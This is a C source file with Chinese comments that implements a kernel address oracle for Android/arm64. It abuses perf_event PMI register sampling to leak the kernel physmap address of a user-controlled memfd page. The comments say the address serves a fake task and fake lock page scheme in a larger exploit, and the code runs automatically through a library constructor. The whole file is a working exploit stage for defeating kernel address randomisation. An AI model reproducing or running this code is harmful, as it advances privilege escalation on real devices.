/* pmi.c — physmap page oracle for C.05 (port of cannon gl36/t37 PMI oracle)
 *
 * 目标：给一个 mlock 的 memfd 页，求出它在内核线性映射区的 VA（page_base），
 * 用于 cannon 的 fake_task/fake_lock 伪页面方案。
 *
 * 方法（同 cannon t37_pin_page_base）：
 *   - perf_event_open(HARDWARE, CPU_CYCLES, period=4096, full REGS_INTR,
 *     exclude_user=1)
 *   - 循环 pread(memfd) 60000 次；内核走 page cache → 线性映射访问该页，
 *     采样寄存器里会出现 page_base 和 page_base+in-page-offset
 *   - 直方图：physmap 页基址 / vmemmap 域值
 *   - 三重校验：页基址计数、virt_to_page(base) 出现在 vmemmap 值中
 *
 * 只读、不写内核；结果写 /data/local/tmp/pmi.log 与 stderr。
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdarg.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/ioctl.h>
#include <linux/perf_event.h>

#ifndef SYS_memfd_create
#define SYS_memfd_create 279
#endif

#define PAGE_OFFSET   0xffffffc000000000ULL
#define VMEMMAP_START 0xffffffbf00000000ULL
#define STRUCT_PAGE   0x40ULL

static inline uint64_t virt_to_page(uint64_t va){
	return VMEMMAP_START + (((va - PAGE_OFFSET) >> 12) << 6);
}

#define REGS_MASK  0x1FFFFFFFFULL
#define NREGS      33
#define RING_PAGES 1024
#define HB_CAP     300017
#define PHYSMAP_LO 0xffffffc000000000ULL
#define PHYSMAP_HI 0xffffffffff000000ULL

struct kv { uint64_t key; uint64_t cnt; uint32_t ridx; };
static struct kv pb_h[HB_CAP], vm_h[HB_CAP];
static FILE *lf;

static void L(const char *fmt, ...){
	va_list ap; va_start(ap,fmt);
	if(lf){ vfprintf(lf,fmt,ap); fputc('\n',lf); fflush(lf); fsync(fileno(lf)); }
	va_end(ap);
}

static int pmi_open(int *fd_out, uint8_t **ring_out, uint64_t *len_out){
	struct perf_event_attr a; memset(&a,0,sizeof a);
	a.size=sizeof a; a.type=PERF_TYPE_HARDWARE; a.config=PERF_COUNT_HW_CPU_CYCLES;
	a.sample_period=4096;
	a.sample_type=PERF_SAMPLE_IP|PERF_SAMPLE_TID|PERF_SAMPLE_TIME|PERF_SAMPLE_PERIOD|PERF_SAMPLE_REGS_INTR;
	a.sample_regs_intr=REGS_MASK; a.exclude_user=1; a.disabled=1;
	int fd=syscall(SYS_perf_event_open,&a,0,-1,-1,0);
	if(fd<0){ L("perf_event_open errno=%d",errno); return -1; }
	uint64_t len=(RING_PAGES+1)*4096ULL;
	uint8_t *b=mmap(NULL,len,PROT_READ|PROT_WRITE,MAP_SHARED,fd,0);
	if(b==MAP_FAILED){ close(fd); L("mmap ring errno=%d",errno); return -1; }
	ioctl(fd,PERF_EVENT_IOC_RESET,0);
	ioctl(fd,PERF_EVENT_IOC_ENABLE,0);
	*fd_out=fd; *ring_out=b; *len_out=len; return 0;
}

static uint64_t scan(uint8_t *ring, uint64_t *samples_out){
	volatile struct perf_event_mmap_page *up=(void*)ring;
	memset(pb_h,0,sizeof pb_h); memset(vm_h,0,sizeof vm_h);
	__sync_synchronize();
	uint64_t head=up->data_head, cap=RING_PAGES*4096ULL, off=0, samples=0;
	if(head>cap) head=cap;
	while(off+8<=head){
		struct perf_event_header *h=(void*)(ring+4096+off);
		if(h->size<8 || off+h->size>head) break;
		if(h->type==PERF_RECORD_SAMPLE){
			uint8_t *p=(uint8_t*)h+8;
			p+=8; p+=8; p+=8; p+=8;            /* ip,tid,time,period */
			uint64_t abi=*(uint64_t*)p; p+=8;
			if(abi>=1){
				for(int idx=0;idx<NREGS;idx++){
					if(!((REGS_MASK>>idx)&1)) continue;
					uint64_t v; memcpy(&v,p,8); p+=8;
					if(v>=PHYSMAP_LO && v<PHYSMAP_HI &&
					   !(v>=VMEMMAP_START && v<VMEMMAP_START+0x8000000ULL)){
						uint64_t pb=v & ~0xFFFULL;
						uint64_t i=(pb>>7)%HB_CAP;
						while(pb_h[i].cnt && pb_h[i].key!=pb) i=(i+1)%HB_CAP;
						if(!pb_h[i].cnt){ pb_h[i].key=pb; pb_h[i].ridx=idx; }
						pb_h[i].cnt++;
					}
					if(v>=VMEMMAP_START && v<PAGE_OFFSET){
						uint64_t i=(v>>7)%HB_CAP;
						while(vm_h[i].cnt && vm_h[i].key!=v) i=(i+1)%HB_CAP;
						if(!vm_h[i].cnt){ vm_h[i].key=v; vm_h[i].ridx=idx; }
						vm_h[i].cnt++;
					}
				}
				samples++;
			}
		}
		off+=h->size;
	}
	*samples_out=samples;
	return head;
}

static uint64_t vm_count(uint64_t val){
	uint64_t i=(val>>7)%HB_CAP;
	while(vm_h[i].cnt && vm_h[i].key!=val) i=(i+1)%HB_CAP;
	return vm_h[i].cnt;
}

static int triple(uint64_t pb){
	uint64_t i=(pb>>7)%HB_CAP;
	while(pb_h[i].cnt && pb_h[i].key!=pb) i=(i+1)%HB_CAP;
	int c=0;
	if(pb_h[i].cnt>20) c+=1;
	if(vm_count(virt_to_page(pb))>20) c+=2;
	return c;
}

__attribute__((constructor))
static void main_pmi(void){
	lf=fopen("/data/local/tmp/pmi.log","w");
	L("[pmi] start");
	int fd=syscall(SYS_memfd_create,"pmi",0);
	if(fd<0){ L("memfd errno=%d",errno); return; }
	if(ftruncate(fd,4096)){ L("ftruncate errno=%d",errno); return; }
	static uint8_t page[4096] __attribute__((aligned(4096)));
	memset(page,0x41,sizeof page);
	if(pwrite(fd,page,4096,0)!=4096){ L("pwrite errno=%d",errno); return; }
	uint8_t *m=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED,fd,0);
	if(m==MAP_FAILED){ L("mmap errno=%d",errno); return; }
	if(mlock(m,4096)) L("mlock errno=%d (continue)",errno);

	int pfd; uint8_t *ring; uint64_t rlen;
	if(pmi_open(&pfd,&ring,&rlen)){ L("pmi_open FAIL"); return; }
	uint8_t buf[4096];
	for(int i=0;i<60000;i++) if(pread(fd,buf,4096,0)<0){ L("pread errno=%d i=%d",errno,i); break; }
	ioctl(pfd,PERF_EVENT_IOC_DISABLE,0);
	uint64_t samples=0; scan(ring,&samples);
	L("[pmi] run1 samples=%llu",(unsigned long long)samples);

	uint64_t best=0,bestcnt=0;
	for(uint64_t i=0;i<HB_CAP;i++) if(pb_h[i].cnt>bestcnt){ bestcnt=pb_h[i].cnt; best=pb_h[i].key; }
	L("[pmi] top-physmap=%016lx n=%llu",(unsigned long long)best,(unsigned long long)bestcnt);

	uint64_t cand=0,score=0;
	for(uint64_t i=0;i<HB_CAP;i++){
		if(!pb_h[i].cnt) continue;
		uint64_t s=vm_count(virt_to_page(pb_h[i].key));
		if(s>score){ score=s; cand=pb_h[i].key; }
	}
	if(!cand || score<20){ L("[pmi] decisive check FAILED (score=%llu)",(unsigned long long)score); }
	else L("[pmi] candidate=%016lx pageptr=%llu triple=%d/3",(unsigned long long)cand,(unsigned long long)score,triple(cand));
	munmap(ring,rlen); close(pfd);
	L("[pmi] done");
}
